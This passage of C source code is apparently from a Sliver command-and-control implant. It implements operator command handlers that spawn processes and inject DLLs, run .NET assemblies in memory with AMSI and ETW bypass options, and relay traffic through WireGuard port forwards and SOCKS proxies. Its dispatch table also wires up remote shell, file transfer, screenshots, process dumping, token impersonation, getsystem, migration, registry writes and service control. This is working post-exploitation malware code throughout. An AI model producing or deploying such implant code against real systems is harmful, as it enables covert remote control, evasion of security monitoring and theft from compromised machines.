      return sliver_empty_response_encode(out, "spawndll: malformed request");
    }
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "spawndll: Data is required");
  }
  if (process_name[0] == 0) {
    return sliver_empty_response_encode(out, "spawndll: ProcessName is required");
  }
  memset(&sreq, 0, sizeof(sreq));
  sreq.process_name = process_name;
  sreq.process_args = process_args;
  sreq.args = args;
  sreq.ppid = ppid;
  sreq.kill = kill;
  sreq.offset = offset;
  sreq.data = data;
  sreq.data_len = data_len;
  sliver_buf_init(&captured);
  sliver_buf_init(&errbuf);
  rc = sliver_spawndll_run(&sreq, &captured, &errbuf, &pid, &status);
  if (rc == SLIVER_SIDELOAD_UNSUPPORTED) {
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(out, "spawndll: not implemented on this platform");
  }
  if (rc != SLIVER_SIDELOAD_OK || errbuf.len > 0) {
    char msg[512];
    size_t n = errbuf.len < sizeof(msg) - 1 ? errbuf.len : sizeof(msg) - 1;
    if (n > 0) {
      memcpy(msg, errbuf.data, n);
    }
    msg[n] = 0;
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(out, n > 0 ? msg : "spawndll: could not start the host process");
  }
  LOG_DEBUG("rpc: spawndll ran in pid %u (status %u, %u bytes)", (unsigned)pid, (unsigned)status,
            (unsigned)captured.len);
  if (captured.len > 0) {
    (void)sliver_buf_put_bytes(out, 1, captured.data, captured.len);
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&errbuf);
  return 0;
}

typedef struct {
  uint8_t *data;
  size_t len;
  int64_t envelope_id;
} spawndll_job_t;

static void spawndll_worker(void *arg) {
  spawndll_job_t *job = (spawndll_job_t *)arg;
  sliver_envelope_t req;
  sliver_buf_t out;

  memset(&req, 0, sizeof(req));
  req.id = job->envelope_id;
  req.data = job->data;
  req.data_len = job->len;
  sliver_buf_init(&out);
  if (run_spawndll_command(&req, &out) != 0) {
    sliver_buf_free(&out);
    sliver_buf_init(&out);
    (void)sliver_empty_response_encode(&out, "spawndll: failed to encode the response");
  }
  (void)sliver_rpc_send_async((uint64_t)job->envelope_id, SLIVER_MSG_SPAWN_DLL, out.data, out.len);
  sliver_buf_free(&out);
  free(job->data);
  free(job);
}

int handle_spawn_dll(const sliver_envelope_t *req, sliver_buf_t *out) {
  spawndll_job_t *job = (spawndll_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *thread;

  (void)out;
  if (job == NULL) {
    return -1;
  }
  if (req->data_len > 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  job->len = req->data_len;
  job->envelope_id = req->id;
  thread = sliver_thread_create(spawndll_worker, job);
  if (thread == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(thread);
  return -2; /* the worker answers with the request envelope id */
}



/* InvokeInProcExecuteAssemblyReq { Data(1), Arguments(2), Runtime(3), AmsiBypass(4), EtwBypass(5) }.
 * Data is the raw managed assembly (the server does NOT run Donut on this path). Runs on a worker
 * because CLR loading/invocation of a long assembly must not stall the session read loop. */
static int run_inproc_executeassembly_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char runtime[64];
  char *args[SLIVER_EXEC_MAX_ARGS];
  size_t argc = 0;
  int amsi = 0;
  int etw = 0;
  sliver_reader_t r;
  uint32_t field, wire;
  sliver_buf_t captured;
  sliver_buf_t errbuf;
  int rc;
  size_t i;

  runtime[0] = 0;
  memset(args, 0, sizeof(args));
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed Data");
      }
      continue;
    }
    if (wire == 2) {
      const uint8_t *bytes = NULL;
      size_t n = 0;
      if ((field == 2 || field == 3) && sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed request");
      }
      if (field == 3) {
        if (n >= sizeof(runtime)) n = sizeof(runtime) - 1;
        memcpy(runtime, bytes, n);
        runtime[n] = 0;
        continue;
      }
      if (field == 2) {
        if (argc < SLIVER_EXEC_MAX_ARGS) {
          char *a = (char *)calloc(1, n + 1);
          if (a != NULL) {
            if (n > 0) memcpy(a, bytes, n);
            args[argc++] = a;
          }
        }
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed request");
      }
      continue;
    }
    if (wire == 0) {
      uint64_t v = 0;
      if (sliver_reader_varint(&r, &v) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed request");
      }
      if (field == 4) {
        amsi = v != 0;
      } else if (field == 5) {
        etw = v != 0;
      }
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "execute-assembly: malformed request");
    }
  }
  if (data == NULL || data_len == 0) {
    for (i = 0; i < argc; ++i) free(args[i]);
    return sliver_empty_response_encode(out, "execute-assembly: Data is required");
  }
  sliver_buf_init(&captured);
  sliver_buf_init(&errbuf);
  rc = sliver_inproc_assembly_run(data, data_len, (const char *const *)args, argc, runtime, amsi,
                                  etw, &captured, &errbuf);
  for (i = 0; i < argc; ++i) {
    free(args[i]);
  }
  if (rc != 0) {
    char msg[512];
    size_t n = errbuf.len < sizeof(msg) - 1 ? errbuf.len : sizeof(msg) - 1;
    if (n > 0) memcpy(msg, errbuf.data, n);
    msg[n] = 0;
    sliver_buf_free(&captured);
    sliver_buf_free(&errbuf);
    return sliver_empty_response_encode(out, n > 0 ? msg : "execute-assembly: in-process run failed");
  }
  LOG_DEBUG("rpc: execute-assembly in-process done (%u bytes)", (unsigned)captured.len);
  if (captured.len > 0) {
    (void)sliver_buf_put_bytes(out, 1, captured.data, captured.len);
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&errbuf);
  return 0;
}

typedef struct {
  uint8_t *data;
  size_t len;
  int64_t envelope_id;
} inprocasm_job_t;

static void inprocasm_worker(void *arg) {
  inprocasm_job_t *job = (inprocasm_job_t *)arg;
  sliver_envelope_t req;
  sliver_buf_t out;

  memset(&req, 0, sizeof(req));
  req.id = job->envelope_id;
  req.data = job->data;
  req.data_len = job->len;
  sliver_buf_init(&out);
  if (run_inproc_executeassembly_command(&req, &out) != 0) {
    sliver_buf_free(&out);
    sliver_buf_init(&out);
    (void)sliver_empty_response_encode(&out, "execute-assembly: failed to encode the response");
  }
  (void)sliver_rpc_send_async((uint64_t)job->envelope_id, SLIVER_MSG_EXECUTE_ASSEMBLY, out.data,
                              out.len);
  sliver_buf_free(&out);
  free(job->data);
  free(job);
}

static int handle_inproc_execute_assembly(const sliver_envelope_t *req, sliver_buf_t *out) {
  inprocasm_job_t *job = (inprocasm_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *thread;

  (void)out;
  if (job == NULL) {
    return -1;
  }
  if (req->data_len > 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  job->len = req->data_len;
  job->envelope_id = req->id;
  thread = sliver_thread_create(inprocasm_worker, job);
  if (thread == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(thread);
  return -2; /* the worker answers with the request envelope id */
}

/* --- WireGuard port forwarders (wg-portfwd add / rm / list) ------------ */

static int handle_wg_portfwd_add(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_wg_portfwd_start_req_t sreq;
  sliver_wgfwd_t *f = sliver_wgfwd_current();
  int32_t id = 0;
  char local[64];
  char err[128];

  if (sliver_wg_portfwd_start_req_decode(req->data, req->data_len, &sreq) != 0) {
    return sliver_wg_portfwd_encode(out, 0, NULL, NULL, "wg-portfwd add: malformed request");
  }
  if (f == NULL) {
    return sliver_wg_portfwd_encode(out, 0, NULL, NULL,
                                     "wg-portfwd add: no WireGuard tunnel on this session");
  }
  if (sliver_wgfwd_add(f, sreq.local_port, sreq.remote, &id, local, sizeof(local)) != 0) {
    (void)snprintf(err, sizeof(err), "wg-portfwd add: cannot listen on port %d (%s)",
                   (int)sreq.local_port,
                   sreq.local_port <= 0 || sreq.local_port > 65535
                       ? "invalid port"
                       : "invalid target or no free forwarder slot");
    return sliver_wg_portfwd_encode(out, 0, NULL, NULL, err);
  }
  return sliver_wg_portfwd_encode(out, id, local, sreq.remote, NULL);
}

static int handle_wg_portfwd_rm(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t id = 0;
  sliver_wgfwd_t *f = sliver_wgfwd_current();
  sliver_wgfwd_entry_t e;
  char err[96];

  if (sliver_wg_portfwd_stop_req_decode(req->data, req->data_len, &id) != 0) {
    return sliver_wg_portfwd_encode(out, 0, NULL, NULL, "wg-portfwd rm: malformed request");
  }
  if (f == NULL) {
    return sliver_wg_portfwd_encode(out, 0, NULL, NULL,
                                     "wg-portfwd rm: no WireGuard tunnel on this session");
  }
  if (sliver_wgfwd_remove(f, id, &e) != 0) {
    (void)snprintf(err, sizeof(err), "no forwarder found for id %d", (int)id);
    return sliver_wg_portfwd_encode(out, 0, NULL, NULL, err);
  }
  return sliver_wg_portfwd_encode(out, e.id, e.local, e.remote, NULL);
}

static int handle_wg_portfwd_list(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_wgfwd_t *f = sliver_wgfwd_current();
  sliver_wgfwd_entry_t entries[16];
  sliver_wg_fwd_info_t info[16];
  int count = 0;
  int n = 0;
  int i;

  (void)req;
  if (f != NULL) {
    count = sliver_wgfwd_count(f);
    if (count > 16) {
      count = 16;
    }
    for (i = 0; i < count; ++i) {
      if (sliver_wgfwd_get(f, i, &entries[n]) == 0) {
        n++;
      }
    }
  }
  for (i = 0; i < n; ++i) {
    info[i].id = entries[i].id;
    info[i].local = entries[i].local;
    info[i].remote = entries[i].remote;
  }
  return sliver_wg_forwarders_encode(out, info, (size_t)n, NULL);
}

/* --- WireGuard SOCKS servers (wg-socks start / stop / list) ------------ */

static int handle_wg_socks_start(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t port = 0;
  int32_t id = 0;
  sliver_wgfwd_t *f = sliver_wgfwd_current();
  char local[64];
  char err[128];

  if (sliver_wg_socks_start_req_decode(req->data, req->data_len, &port) != 0) {
    return sliver_wg_socks_encode(out, 0, NULL, "wg-socks start: malformed request");
  }
  if (f == NULL) {
    return sliver_wg_socks_encode(out, 0, NULL,
                                  "wg-socks start: no WireGuard tunnel on this session");
  }
  if (sliver_wgfwd_socks_add(f, port, &id, local, sizeof(local)) != 0) {
    (void)snprintf(err, sizeof(err),
                   "wg-socks start: cannot listen on port %d (invalid port or no free slot)",
                   (int)port);
    return sliver_wg_socks_encode(out, 0, NULL, err);
  }
  return sliver_wg_socks_encode(out, id, local, NULL);
}

static int handle_wg_socks_stop(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t id = 0;
  int32_t rid = 0;
  sliver_wgfwd_t *f = sliver_wgfwd_current();
  char local[64];
  char err[96];

  if (sliver_wg_socks_stop_req_decode(req->data, req->data_len, &id) != 0) {
    return sliver_wg_socks_encode(out, 0, NULL, "wg-socks stop: malformed request");
  }
  if (f == NULL) {
    return sliver_wg_socks_encode(out, 0, NULL,
                                  "wg-socks stop: no WireGuard tunnel on this session");
  }
  if (sliver_wgfwd_socks_remove(f, id, &rid, local, sizeof(local)) != 0) {
    (void)snprintf(err, sizeof(err), "no server found for id %d", (int)id);
    return sliver_wg_socks_encode(out, 0, NULL, err);
  }
  return sliver_wg_socks_encode(out, rid, local, NULL);
}

static int handle_wg_socks_list(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_wgfwd_t *f = sliver_wgfwd_current();
  sliver_wg_socks_info_t info[8];
  int32_t ids[8];
  char locals[8][64];
  int count = 0;
  int n = 0;
  int i;

  (void)req;
  if (f != NULL) {
    count = sliver_wgfwd_socks_count(f);
    if (count > 8) {
      count = 8;
    }
    for (i = 0; i < count; ++i) {
      if (sliver_wgfwd_socks_get(f, i, &ids[n], locals[n], sizeof(locals[n])) == 0) {
        n++;
      }
    }
  }
  for (i = 0; i < n; ++i) {
    info[i].id = ids[i];
    info[i].local = locals[i];
  }
  return sliver_wg_socks_servers_encode(out, info, (size_t)n, NULL);
}

static const rpc_entry_t g_handlers[] = {
  {SLIVER_MSG_EXECUTE_WINDOWS_REQ, SLIVER_MSG_EXECUTE_WINDOWS, handle_execute_windows_async_entry},
  {SLIVER_MSG_CHOWN_REQ, SLIVER_MSG_CHOWN, handle_chown},
  {SLIVER_MSG_KILL_SESSION_REQ, 0, handle_kill_session},
  {SLIVER_MSG_MEMFILES_LIST_REQ, SLIVER_MSG_LS, handle_memfiles_list},
  {SLIVER_MSG_MEMFILES_ADD_REQ, SLIVER_MSG_MEMFILES_ADD, handle_memfiles_add},
  {SLIVER_MSG_MEMFILES_RM_REQ, SLIVER_MSG_MEMFILES_RM, handle_memfiles_rm},
  {SLIVER_MSG_SET_ENV_REQ, SLIVER_MSG_SET_ENV, handle_setenv},
  {SLIVER_MSG_UNSET_ENV_REQ, SLIVER_MSG_UNSET_ENV, handle_unsetenv},
  {SLIVER_MSG_PING, SLIVER_MSG_PING, handle_ping_impl},
  {SLIVER_MSG_LS_REQ, SLIVER_MSG_LS, sliver_rpc_handle_ls},
  {SLIVER_MSG_PWD_REQ, SLIVER_MSG_PWD, sliver_rpc_handle_pwd},
  {SLIVER_MSG_CD_REQ, SLIVER_MSG_PWD, sliver_rpc_handle_cd},
  {SLIVER_MSG_RM_REQ, SLIVER_MSG_RM, sliver_rpc_handle_rm},
  {SLIVER_MSG_MKDIR_REQ, SLIVER_MSG_MKDIR, sliver_rpc_handle_mkdir},
  {SLIVER_MSG_PS_REQ, SLIVER_MSG_PS, sliver_rpc_handle_ps},
  {SLIVER_MSG_TERMINATE_REQ, SLIVER_MSG_TERMINATE, sliver_rpc_handle_terminate},
  {SLIVER_MSG_ENV_REQ, SLIVER_MSG_ENV, sliver_rpc_handle_env},
  {SLIVER_MSG_DOWNLOAD_REQ, SLIVER_MSG_DOWNLOAD, sliver_rpc_handle_download},
  {SLIVER_MSG_UPLOAD_REQ, SLIVER_MSG_UPLOAD, sliver_rpc_handle_upload},
  {SLIVER_MSG_EXECUTE_REQ, SLIVER_MSG_EXECUTE_REQ, sliver_rpc_handle_execute_async_entry},
  {SLIVER_MSG_SHELL_REQ, SLIVER_MSG_SHELL, sliver_rpc_handle_shell},
  {SLIVER_MSG_TUNNEL_DATA, 0, sliver_rpc_handle_tunnel_data},
  {SLIVER_MSG_SOCKS_DATA, 0, sliver_rpc_handle_socks_data},
  {SLIVER_MSG_TUNNEL_CLOSE, 0, sliver_rpc_handle_tunnel_close},
  {SLIVER_MSG_SHELL_RESIZE_REQ, 0, sliver_rpc_handle_shell_resize},
  {SLIVER_MSG_PORTFWD_REQ, SLIVER_MSG_PORTFWD, sliver_rpc_handle_portfwd},
  {SLIVER_MSG_RPORTFWD_START_LISTENER_REQ, SLIVER_MSG_RPORTFWD_LISTENER,
   sliver_rpc_handle_rportfwd_start},
  {SLIVER_MSG_RPORTFWD_STOP_LISTENER_REQ, SLIVER_MSG_RPORTFWD_LISTENER,
   sliver_rpc_handle_rportfwd_stop},
  {SLIVER_MSG_RPORTFWD_LISTENERS_REQ, SLIVER_MSG_RPORTFWD_LISTENERS,
   sliver_rpc_handle_rportfwd_list},
  {SLIVER_MSG_SCREENSHOT_REQ, SLIVER_MSG_SCREENSHOT, handle_screenshot},
  {SLIVER_MSG_SPAWN_DLL_REQ, SLIVER_MSG_SPAWN_DLL, handle_spawn_dll},
  {SLIVER_MSG_GETPRIVS_REQ, SLIVER_MSG_GETPRIVS_REQ, handle_getprivs},
  {SLIVER_MSG_IFCONFIG_REQ, SLIVER_MSG_IFCONFIG, handle_ifconfig},
  {SLIVER_MSG_NETSTAT_REQ, SLIVER_MSG_NETSTAT, handle_netstat},
  {SLIVER_MSG_MOUNT_REQ, SLIVER_MSG_MOUNT, handle_mount},
  {SLIVER_MSG_EXECUTE_CHILDREN_REQ, SLIVER_MSG_EXECUTE_CHILDREN_REQ, handle_execute_children},
  {SLIVER_MSG_GREP_REQ, SLIVER_MSG_GREP_REQ, handle_grep_v2},
  {SLIVER_MSG_MAKE_TOKEN_REQ, SLIVER_MSG_MAKE_TOKEN, handle_make_token},
  {SLIVER_MSG_RUNAS_REQ, SLIVER_MSG_RUNAS, handle_runas},
  {SLIVER_MSG_TASK_REQ, SLIVER_MSG_TASK_REQ, handle_task},
  {SLIVER_MSG_INVOKE_EXECUTE_ASSEMBLY_REQ, SLIVER_MSG_EXECUTE_ASSEMBLY, handle_execute_assembly},
  {SLIVER_MSG_INVOKE_IN_PROC_EXECUTE_ASSEMBLY_REQ, SLIVER_MSG_EXECUTE_ASSEMBLY, handle_inproc_execute_assembly},
  {SLIVER_MSG_SIDELOAD_REQ, SLIVER_MSG_SIDELOAD, handle_sideload},
  {SLIVER_MSG_INVOKE_MIGRATE_REQ, SLIVER_MSG_INVOKE_MIGRATE_REQ, handle_migrate},
  {SLIVER_MSG_REGISTER_EXTENSION_REQ, SLIVER_MSG_REGISTER_EXTENSION_REQ, handle_register_extension},
  {SLIVER_MSG_LIST_EXTENSIONS_REQ, SLIVER_MSG_LIST_EXTENSIONS_REQ, handle_list_extensions},
  {SLIVER_MSG_CALL_EXTENSION_REQ, SLIVER_MSG_CALL_EXTENSION_REQ, handle_call_extension},
  {SLIVER_MSG_REGISTER_WASM_EXTENSION_REQ, SLIVER_MSG_REGISTER_WASM_EXTENSION, handle_register_wasm_extension},
  {SLIVER_MSG_DEREGISTER_WASM_EXTENSION_REQ, SLIVER_MSG_REGISTER_WASM_EXTENSION, handle_deregister_wasm_extension},
  {SLIVER_MSG_LIST_WASM_EXTENSIONS_REQ, SLIVER_MSG_LIST_WASM_EXTENSIONS, handle_list_wasm_extensions},
  {SLIVER_MSG_EXEC_WASM_EXTENSION_REQ, SLIVER_MSG_EXEC_WASM_EXTENSION, handle_exec_wasm_extension},
  {SLIVER_MSG_SSH_COMMAND_REQ, SLIVER_MSG_SSH_COMMAND_REQ, handle_ssh_command},
  {SLIVER_MSG_INVOKE_GETSYSTEM_REQ, SLIVER_MSG_GETSYSTEM, handle_getsystem},
  {SLIVER_MSG_REGISTRY_READ_HIVE_REQ, SLIVER_MSG_REGISTRY_READ_HIVE_REQ, handle_reg_read_hive},
  {SLIVER_MSG_SERVICES_REQ, SLIVER_MSG_SERVICES_REQ, handle_services},
  {SLIVER_MSG_SERVICE_DETAIL_REQ, SLIVER_MSG_SERVICE_DETAIL_REQ, handle_service_detail},
  {SLIVER_MSG_STOP_SERVICE_REQ, SLIVER_MSG_STOP_SERVICE, handle_service_stop},
  {SLIVER_MSG_REMOVE_SERVICE_REQ, SLIVER_MSG_REMOVE_SERVICE, handle_service_remove},
  {SLIVER_MSG_PROCESS_DUMP_REQ, SLIVER_MSG_PROCESS_DUMP, handle_procdump},
  {SLIVER_MSG_RECONFIGURE_REQ, SLIVER_MSG_RECONFIGURE, handle_reconfigure},
  {SLIVER_MSG_START_SERVICE_BY_NAME_REQ, SLIVER_MSG_START_SERVICE_BY_NAME_REQ, handle_service_start},
  {SLIVER_MSG_REV_TO_SELF_REQ, SLIVER_MSG_REV_TO_SELF, handle_rev2self},
  {SLIVER_MSG_IMPERSONATE_REQ, SLIVER_MSG_IMPERSONATE, handle_impersonate},
  {SLIVER_MSG_START_SERVICE_REQ, SLIVER_MSG_START_SERVICE, handle_start_service},
  {SLIVER_MSG_REGISTRY_READ_REQ, SLIVER_MSG_REGISTRY_READ_REQ, handle_reg_read},
  {SLIVER_MSG_REGISTRY_WRITE_REQ, SLIVER_MSG_REGISTRY_WRITE_REQ, handle_reg_write},
  {SLIVER_MSG_REGISTRY_CREATE_KEY_REQ, SLIVER_MSG_REGISTRY_CREATE_KEY_REQ, handle_reg_create},
  {SLIVER_MSG_REGISTRY_SUBKEYS_LIST_REQ, SLIVER_MSG_REGISTRY_SUBKEYS_LIST_REQ, handle_reg_subkeys},
  {SLIVER_MSG_REGISTRY_LIST_VALUES_REQ, SLIVER_MSG_REGISTRY_LIST_VALUES_REQ, handle_reg_values},
  {SLIVER_MSG_REGISTRY_DELETE_KEY_REQ, SLIVER_MSG_REGISTRY_DELETE_KEY_REQ, handle_reg_delete},
  {SLIVER_MSG_CP_REQ, SLIVER_MSG_CP, handle_cp_async},
  {SLIVER_MSG_MV_REQ, SLIVER_MSG_MV, handle_mv_async},
  {SLIVER_MSG_CHMOD_REQ, SLIVER_MSG_CHMOD, handle_chmod_async},
  {SLIVER_MSG_CHTIMES_REQ, SLIVER_MSG_CHTIMES, handle_chtimes_async},
  {SLIVER_MSG_CURRENT_TOKEN_OWNER_REQ, SLIVER_MSG_CURRENT_TOKEN_OWNER, sliver_rpc_handle_token_owner},
  {SLIVER_MSG_WG_START_PORTFWD_REQ, SLIVER_MSG_WG_START_PORTFWD_REQ, handle_wg_portfwd_add},
  {SLIVER_MSG_WG_STOP_PORTFWD_REQ, SLIVER_MSG_WG_STOP_PORTFWD_REQ, handle_wg_portfwd_rm},
  {SLIVER_MSG_WG_LIST_FORWARDERS_REQ, SLIVER_MSG_WG_LIST_FORWARDERS_REQ, handle_wg_portfwd_list},
  {SLIVER_MSG_WG_START_SOCKS_REQ, SLIVER_MSG_WG_START_SOCKS_REQ, handle_wg_socks_start},
  {SLIVER_MSG_WG_STOP_SOCKS_REQ, SLIVER_MSG_WG_STOP_SOCKS_REQ, handle_wg_socks_stop},
  {SLIVER_MSG_WG_LIST_SOCKS_REQ, SLIVER_MSG_WG_LIST_SOCKS_REQ, handle_wg_socks_list},
};

void sliver_rpc_result_free(sliver_rpc_result_t *result) {
  if (result == NULL) {
    return;
  }
  sliver_buf_free(&result->message);
  result->handled = 0;
  result->no_response = 0;
  result->resp_type = 0;
}

/* --- transport reply budget --------------------------------------------- */
/* Set by the mode once the channel is dialed: 0 means "no practical limit". DNS
 * sets it to ~48 KiB, because one envelope there costs ~1900 single-packet queries
 * and the server's RPC deadline expires long before the transfer finishes. */
static size_t g_rpc_reply_limit = 0;

void sliver_rpc_set_reply_limit(size_t limit) {
  g_rpc_reply_limit = limit;
}

size_t sliver_rpc_reply_limit(void) {
  return g_rpc_reply_limit;
}
/* --- readable handler failures ------------------------------------------ */
/* A handler that returns -1 used to surface as UnknownMessageType on the peer, so
 * the operator saw "message type unknown" instead of the real reason. Handlers can
 * record a one-line reason here; dispatch then answers with the expected response
 * type carrying Response.Err. */
static char g_rpc_err[192];

void sliver_rpc_set_error(const char *fmt, ...) {
  va_list ap;
  if (fmt == NULL) {
    g_rpc_err[0] = '\0';
    return;
  }
  va_start(ap, fmt);
  vsnprintf(g_rpc_err, sizeof(g_rpc_err), fmt, ap);
  va_end(ap);
}

static const char *rpc_error_text(uint32_t type) {
  static char buf[224];
  if (g_rpc_err[0] != '\0') {
    return g_rpc_err;
  }
  (void)snprintf(buf, sizeof(buf), "rpc: message type %u failed", (unsigned)type);
  return buf;
}

/* --- Ping (P0) ---------------------------------------------------------- */
static int handle_ping_impl(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t nonce = 0;
  /* Ping is special: the answer is the request message with the same nonce. */
  (void)sliver_ping_decode_nonce(req->data, req->data_len, &nonce);
  return sliver_ping_encode(out, nonce);
}

/* --- Windows-only commands on other platforms ---------------------------- */

void sliver_rpc_dispatch(const sliver_envelope_t *req, sliver_rpc_result_t *result) {
  size_t i;

  if (result == NULL) {
    return;
  }
  sliver_buf_init(&result->message);
  result->handled = 0;
  result->no_response = 0;
  result->resp_type = 0;
  if (req == NULL) {
    return;
  }
  g_rpc_err[0] = '\0'; /* never let a previous failure leak into this one */
  for (i = 0; i < sizeof(g_handlers) / sizeof(g_handlers[0]); ++i) {
    if (g_handlers[i].req_type != req->type) {
      continue;
    }
    {
      int hrc;
      {
        const char *only = sliver_platform_unsupported_name(req->type);
        if (only != NULL) {
          char only_msg[128];
          (void)snprintf(only_msg, sizeof(only_msg), "%s: unsupported on this platform", only);
          LOG_WARN("rpc: %s", only_msg);
          result->handled = g_handlers[i].resp_type != 0;
          result->resp_type = g_handlers[i].resp_type;
          if (result->handled) {
            (void)sliver_empty_response_encode(&result->message, only_msg);
          }
          return;
        }
      }
      /* Which handler a message id actually hits: `execute` and
       * `execute -o` arrive as ExecuteReq(44) and ExecuteWindowsReq(70)
       * respectively, and guessing wrong wasted a debugging round. */
      LOG_DEBUG("rpc: type %u -> handler table row %u", req->type, (unsigned)i);
      hrc = g_handlers[i].fn(req, &result->message);
      result->handled = 1;
      if (hrc == -2) {
        /* Handler replied (or deliberately stayed silent) itself. */
        result->no_response = 1;
        result->resp_type = 0;
        sliver_buf_free(&result->message);
        sliver_buf_init(&result->message);
      } else if (hrc == 0) {
        result->resp_type = g_handlers[i].resp_type;
      } else if (g_handlers[i].resp_type != 0) {
        /* Handler failed, but the response type is known: answer with it carrying
         * Response.Err so the operator sees the real reason (a bare
         * UnknownMessageType hides every failure behind "unknown type"). */
        LOG_ERROR("rpc: handler for type %u failed: %s", req->type, rpc_error_text(req->type));
        sliver_buf_free(&result->message);
        sliver_buf_init(&result->message);
        if (sliver_empty_response_encode(&result->message, rpc_error_text(req->type)) != 0) {
          result->handled = 0;
          result->resp_type = 0;
        } else {
          result->handled = 1;
          result->resp_type = g_handlers[i].resp_type;
        }
      } else {
        /* Fire-and-forget row: there is no response type to answer on, and replying
         * UnknownMessageType would tell the server "this implant does not know the
         * message" - a lie that hides the real failure. Stay silent and log instead. */
        LOG_ERROR("rpc: handler for type %u failed (fire-and-forget row, no reply sent)",
                  req->type);
        result->handled = 0;
        result->no_response = 1;
        result->resp_type = 0;
        sliver_buf_free(&result->message);
        sliver_buf_init(&result->message);
      }
    }
    return;
  }
}
/* --- handler table introspection (tests) --------------------------------- */
size_t sliver_rpc_table_count(void) {
  return sizeof(g_handlers) / sizeof(g_handlers[0]);
}

int sliver_rpc_table_info(size_t index, uint32_t *req_type, uint32_t *resp_type,
                          int *has_handler) {
  size_t count = sizeof(g_handlers) / sizeof(g_handlers[0]);

  if (index >= count) {
    return -1;
  }
  if (req_type != NULL) {
    *req_type = g_handlers[index].req_type;
  }
  if (resp_type != NULL) {
    *resp_type = g_handlers[index].resp_type;
  }
  if (has_handler != NULL) {
    *has_handler = g_handlers[index].fn != NULL;
  }
  return 0;
}
